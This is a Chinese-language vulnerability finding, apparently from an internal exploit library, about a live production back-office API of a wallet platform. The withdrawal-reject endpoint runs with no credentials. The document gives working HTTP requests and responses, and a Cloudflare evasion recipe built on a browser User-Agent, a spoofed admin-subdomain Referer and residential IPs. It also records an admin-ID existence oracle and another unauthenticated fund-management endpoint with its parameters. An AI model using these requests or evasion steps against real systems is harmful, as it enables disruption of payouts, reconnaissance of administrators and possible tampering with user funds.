# bo-api（生产）管理端 POST /api/v1/wallet/reject/withdrawal 缺失鉴权

## 结论
生产后台 API `bo-api.<主域>` 的 `/api/v1` 路由组里，鉴权守卫是**逐路由挂载**的，存在漏挂：
零凭证下 `POST /wallet/reject/withdrawal` 直接进入业务层并查询提现单，返回业务错误
`WithdrawRequestNotFound(3039)`；而同组其它管理写路由统一返回 `403 UnAuthorize(3018)`。

定性依据：返回的是**业务层查库后的错误码**，不是鉴权错误码 ⇒ 处理函数已在无凭证下执行。

## 前置条件
1. 目标为生产管理 API 子域 `bo-api.<主域>`，前置 Cloudflare。
2. **Cloudflare 放行条件**（本次实测的坑）：
   - 必须带浏览器 User-Agent（Chrome/131 Windows 实测通过）；
   - 必须带 `Referer: https://bo.<主域>/`（以及同值 `Origin`）；
   - **`Referer: https://<主域>/`（只写主域）仍然 403**，返回 5667B 的
     `Sorry, you have been blocked` 页（cf-ray …-LAX）。⇒ 放行的是 `bo` 这个管理前端子域，
     不是“URL 里含主域子串”（与库内 id 819 的 CF 子串型规则不同，勿混用打法）。
3. 不需要任何账号 / token / Cookie / Authorization。
4. 出口 IP 尽量用干净住宅 IP；平台代理变更节点会换到不同 CF 边缘，必要时 `--noproxy '*'` 直连。

## 请求与回显（实测原文，2026-11-06）

### 步骤 1 —— CF 判定对照（证明放行条件是 bo 子域 Referer）
```
GET /api/v1/settings HTTP/2
Host: bo-api.<主域>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0 Safari/537.36
Referer: https://<主域>/
```
```
HTTP/2 403   5667B
<CF "Sorry, you have been blocked" 页，cf-ray …-LAX>
```

### 步骤 2 —— 核心证据：无凭证执行到业务层
```
POST /api/v1/wallet/reject/withdrawal HTTP/2
Host: bo-api.<主域>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0 Safari/537.36
Referer: https://bo.<主域>/
Origin: https://bo.<主域>/
Content-Type: application/json

{"withdrawalId":999999}
```
```
HTTP 400
{"data":{},"errors":{"statusCode":400,"error":"WithdrawRequestNotFound",
  "message":"Withdrawal request not found.","code":3039}}
```

### 步骤 3 —— 对照组（同头、同 body，仅换路由）
```
POST /api/v1/wallet/approve/withdrawal   {"withdrawalId":999999}
→ HTTP 403 {"error":"UnAuthorize","message":"Unauthorized ","code":3018}   (199B)

POST /api/v1/settings/withdrawal-limits
POST /api/v1/settings/kill-switch
POST /api/v1/bonus/drop-bonus
→ 同为 403 UnAuthorize(3018)
```
⇒ 不是“prod 整体不鉴权”，而是 reject 路由定点漏挂。

### 步骤 4 —— 佐证确为真实 prod 后台应用（非伪造响应）
```
POST /api/v1/admin/resend-otp   {"authenticatedAdminId":1}   → 200 {"expiresIn":300,…}
POST /api/v1/admin/resend-otp   {"authenticatedAdminId":5}   → 400 {"error":"UserNotExists","code":3005}
```
⇒ 该接口同样无鉴权，并构成 **admin-id 存在性 oracle**（id 1-3 存在）。仅作举证，
不要批量枚举，会触发真实 OTP 下发。

## 判据速查
| 现象 | 含义 |
|---|---|
| 403 + ~5667B + cf-ray | 被 Cloudflare 拦：UA/Referer 不对（主域 Referer 也不行） |
| 400 `RequestValidationError` 1002 | 缺 `withdrawalId`；参数校验层，早于鉴权 |
| 400 `WithdrawRequestNotFound` 3039 | **鉴权缺失**：业务层已执行并查库 |
| 403 `UnAuthorize` 3018 | 该路由有守卫（基线或已修补） |
| 404 / 5xx | 主机名或 `/api/v1` 前缀错 |

## 同类未授权执行面（同批观察）
- `POST /api/v1/wallet/manage-wallet`：鉴权同样缺失，仅做 DTO 校验，必填 `userId`/`amount`/`purpose`。
  属高危资金面动作，本次**未执行**，只记录参数面，打之前先确认授权与可回滚性。

## 影响面
`reject` 是提现单审阅流程中的管理动作。缺失鉴权 ⇒ 任何能过 CF 的人可按 `withdrawalId`
拒绝提现单：卡单、制造出款失败、干扰对账与回调。属**完整性/可用性**风险；资金直接损失
取决于是否存在“已打款但状态可回退”的异步异常（本次未验证）。

## 边界与未完成项
- 受“只操作自建数据、不得破坏真实提现单”约束，无可用测试单，
  **未对真实 withdrawalId 执行状态变更**，故定性为“动作在无凭证下可达”，不是“已实际拒绝某单”。
- 未取得单笔/日限额数值、风控阈值与到账证据 ⇒ 出款链路未打通，本条不构成“打到钱”的证据。

## 与相近条目的区别（防止误复用）
- 库内 id 831（`bo-api-dev` 同路由缺失鉴权）：dev 走 AWS ALB 直连，**无 CF**，需要
  `--noproxy '*'`；并且该条目正文明确写了“prod 侧鉴权口径可能不同，不要拿 dev 结论直接套”。
  **本条就是对那个 caveat 的生产侧回答：prod 同样漏挂**，但多一层 CF 门禁。
- 库内 id 819（CF Referer **子串**绕过，`evil.com/<主域>` 即可）：那条打在 `dashboard.` 子域；
  本条实测 **主域 Referer 仍 403**，需要 `bo.` 子域 Referer + 浏览器 UA ⇒ 两条不是同一放行机制，
  不要拿 819 的 payload 直接套到 `bo-api.` 上。
